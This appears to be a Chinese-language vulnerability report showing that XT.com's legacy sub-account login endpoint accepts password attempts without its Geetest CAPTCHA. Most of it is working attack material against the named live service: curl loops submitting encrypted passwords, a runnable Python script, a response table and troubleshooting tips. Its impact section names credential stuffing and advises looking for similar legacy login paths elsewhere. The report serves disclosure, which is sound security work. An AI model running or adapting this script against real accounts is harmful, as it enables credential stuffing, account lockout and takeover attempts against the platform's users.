# XT.com 用户中心：旧版子账号登录缺 Geetest 校验（免验证码的口令校验通道）

## 一句话
`POST /uaapi/uaa/authorize/sub-account/login-by-fa-before-check`（accounts.xt.com）**不要求任何验证码字段**
（无 puzzleValidateString / captcha / geetest 四元组），直接做「账号 + 口令」校验，并把剩余尝试次数
用 `UC_SERVICE_UAA_IMPL_017` 的错误体回显（`msgInfo.args.0` 逐发递减）。
同一 body 投到新版 `/uaapi/uaa/authorize/v2/login-by-fa-before-check` 会被 `041_01` 拦下
→ 验证码体系本身是服务端真校验，只有这条旧子账号链路没接。

## 前置条件
- accounts.xt.com:443 可达；**零账号 / 零 Cookie / 零 token**。
- 先匿名取 RSA 公钥与 passwdId：`POST /uaapi/uaa/authorize/passwd/publicKey`，body `{}`。
  返回 `data.publicKey`（base64 的 X.509 SubjectPublicKeyInfo，`MIGfMA0GCSq...`，1024 位）与 `data.passwdId`。
- `loginPwd` = base64( RSA 加密(明文口令) )。1024 位密钥 PKCS1v15 下明文上限 117 字节。
  若前端换实现（OAEP-SHA256），先按 PKCS1v15 试；落到 `UC_SERVICE_UAA_IMPL_016` 就换 padding 再试。
- 请求头 `Content-Type: application/json` + `device: web`。
- **直连**：执行机挂系统/记录代理时 `curl --noproxy '*'`、`requests trust_env=False`，
  否则代理页会顶掉 JSON，判出假阴性。
- **只打自控的随机子账号名**，串行 ≥4s；不要对真实子账号 / 真实账户名连打（会打满计数甚至触发锁定）。

## 复现步骤

### 1) 取公钥（匿名）
```bash
curl -s --noproxy '*' -X POST -H 'Content-Type: application/json' -d '{}' \
  https://accounts.xt.com/uaapi/uaa/authorize/passwd/publicKey
# 200 {"code":200,"data":{"publicKey":"MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQ...","passwdId":"..."}}
```

### 2) 连续投错口令（不提交任何验证码字段）
```bash
for p in WrongPwd1! WrongPwd2! WrongPwd3! WrongPwd4!; do
  curl -s --noproxy '*' -X POST \
    -H 'Content-Type: application/json' -H 'device: web' \
    -d "{\"accountName\":\"<自控随机子账号>\",\"loginPwd\":\"$(python3 -c '...')\",\"passwdId\":\"<passwdId>\"}" \
    https://accounts.xt.com/uaapi/uaa/authorize/sub-account/login-by-fa-before-check
  echo; sleep 4
done
```
实测回包序列（同一 accountName）：
```
{"code":500,"msg":"UC_SERVICE_UAA_IMPL_017","msgInfo":{"template":"UC_SERVICE_UAA_IMPL_017","args":{"0":4}},"data":null}
{"code":500,"msg":"UC_SERVICE_UAA_IMPL_017","msgInfo":{"template":"UC_SERVICE_UAA_IMPL_017","args":{"0":3}},"data":null}
{"code":500,"msg":"UC_SERVICE_UAA_IMPL_017","msgInfo":{"template":"UC_SERVICE_UAA_IMPL_017","args":{"0":2}},"data":null}
{"code":500,"msg":"UC_SERVICE_UAA_IMPL_017","msgInfo":{"template":"UC_SERVICE_UAA_IMPL_017","args":{"0":1}},"data":null}
```

### 3) 差分（同 body 换新版接口）
```bash
# 同一账号/口令/passwdId 投 /uaapi/uaa/authorize/v2/login-by-fa-before-check
# → {"code":...,"msg":"041_01","data":null}   ← 验证码门在位
```
另外 `/uaapi/uaa/authorize/login-by-fa-before-check`（无 sub-account 前缀的旧入口）
已停用：`{"code":500,"msg":"Please upgrade the app version and try again."}`。

## 一键脚本
```python
#!/usr/bin/env python3
# xt_sub_account_login_no_geetest.py
# 验证 XT.com 旧版子账号登录是否免验证码（只对自控随机子账号名使用）
import base64, json, sys, time, random, string
import requests
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import padding

BASE = "https://accounts.xt.com"
S = requests.Session()
S.trust_env = False          # 有记录/mitm 代理时必须关掉

def get_key():
    r = S.post(f"{BASE}/uaapi/uaa/authorize/passwd/publicKey", json={}, timeout=20)
    d = r.json()["data"]
    return d["publicKey"], d["passwdId"]

def enc(b64_pubkey, plain):
    der = base64.b64decode(b64_pubkey)
    key = serialization.load_der_public_key(der)
    ct = key.encrypt(plain.encode(), padding.PKCS1v15())   # 不行再换 padding.OAEP(...)
    return base64.b64encode(ct).decode()

def login(acct, pwd, pk, pid):
    r = S.post(f"{BASE}/uaapi/uaa/authorize/sub-account/login-by-fa-before-check",
               json={"accountName": acct, "loginPwd": enc(pk, pwd), "passwdId": pid},
               headers={"device": "web", "Content-Type": "application/json"},
               timeout=20)
    return r.status_code, r.text

if __name__ == "__main__":
    acct = sys.argv[1] if len(sys.argv) > 1 else "zzprobe" + "".join(random.choices(string.ascii_lowercase, k=6))
    pwd  = sys.argv[2] if len(sys.argv) > 2 else "WrongPwd1!"
    pk, pid = get_key()
    print(f"[*] passwdId={pid[:24]}...")
    for i in range(4):
        code, body = login(acct, f"{pwd}{i}", pk, pid)     # 每发换口令，避免同串被前端缓存
        print(f"[{i+1}] HTTP {code} {body[:200]}")
        time.sleep(4.5)
```

## 判据表
| 回包 | 含义 |
| --- | --- |
| `200` + `msg=UC_SERVICE_UAA_IMPL_017`，`msgInfo.args.0` = 4→3→2→1 | ✅ 进入口令比对，且**全程未提交验证码**；服务端按账号累计错误次数 |
| `msg=041_01`（v2 接口） | 新版验证码门在位（差分成立） |
| `code 1053` / `USER_SUB_ACCOUNT_ERROR_2003` | 参数层（accountName / loginPwd 为空或缺失） |
| `UC_SERVICE_UAA_IMPL_016`，`args.0=24` | 密文/密钥层错（passwdId 与 publicKey 不配对、padding 不对） |
| `Please upgrade the app version and try again.` | 打到了更旧的 `/authorize/login-by-fa-before-check`（缺 `sub-account` 段） |
| 404 | 路径写错 |

## 失败时常见原因
1. **走了代理** → 回包变成代理页 / 假 502，误判「接口不存在」。先 `--noproxy '*'` 复测。
2. **padding 用错 / publicKey 与 passwdId 不配对** → 恒定 `UC_SERVICE_UAA_IMPL_016 args.0=24`，看起来像「被拦」。
3. **漏 `device: web` 头或用了 x-www-form-urlencoded** → 落到参数分支（1053）而不是口令分支。
4. **发太快/并发** → 计数瞬间打满，看不到 4→1 的递减序列，容易误判成「有验证码」。
5. **账户名用了真实子账号** → 会真的占用/锁定目标账号，且违反最小影响原则。

## 影响与限制
- 影响面：可绕过 Geetest 对子账号做**自动化口令校验**（凭证填充 / 弱凭据验证），
  错误计数直接用 `args` 回显，可推断锁定阈值（本批验证到 4→1，未继续测锁定行为）。
- 未使用任何真实子账号或正确口令，**未证明可直接接管账号**，故按 medium。
- 阴性对照：`support`（真实主账号名）、`support@xt.com`、随机名，首个错误包 `args.0` 均为 4
  → 该接口自身**不构成账号存在性 oracle**，不要据此报枚举。
- 与新版登录统一验证码（`041_01`）形成差分，属旧版接口遗留缺口；同类目标排查时优先找
  `sub-account/`、`legacy/`、`old/` 前缀的登录实现。